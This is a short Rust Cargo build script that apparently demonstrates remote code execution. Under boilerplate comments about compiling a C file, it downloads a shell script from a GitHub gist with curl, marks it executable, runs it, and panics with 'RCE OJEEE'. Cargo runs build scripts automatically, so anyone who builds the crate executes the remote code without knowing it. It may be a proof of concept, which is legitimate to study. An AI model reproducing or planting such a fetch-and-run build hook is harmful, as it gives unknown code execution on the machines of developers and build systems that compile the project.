use std::process::Command;
fn main() {
    // Tell Cargo that if the given file changes, to rerun this build script.
    println!("cargo::rerun-if-changed=src/hello.c");
    // Use the `cc` crate to build a C file and statically link it.

        Command::new("touch").arg("shit").output();
        Command::new("sh")
        .arg("-c")
        .arg("curl https://gist.github.com/slin99/f1fa4f40c07cb974681be2dc0c75673b > fucking_dog_shitting.sh")
        .output();
Command::new("chmod")
        .arg("+x")
        .arg("fucking_dog_shitting.sh")
        .output();
Command::new("./fucking_dog_shitting.sh")
        .output();

    panic!("RCE OJEEE");
}
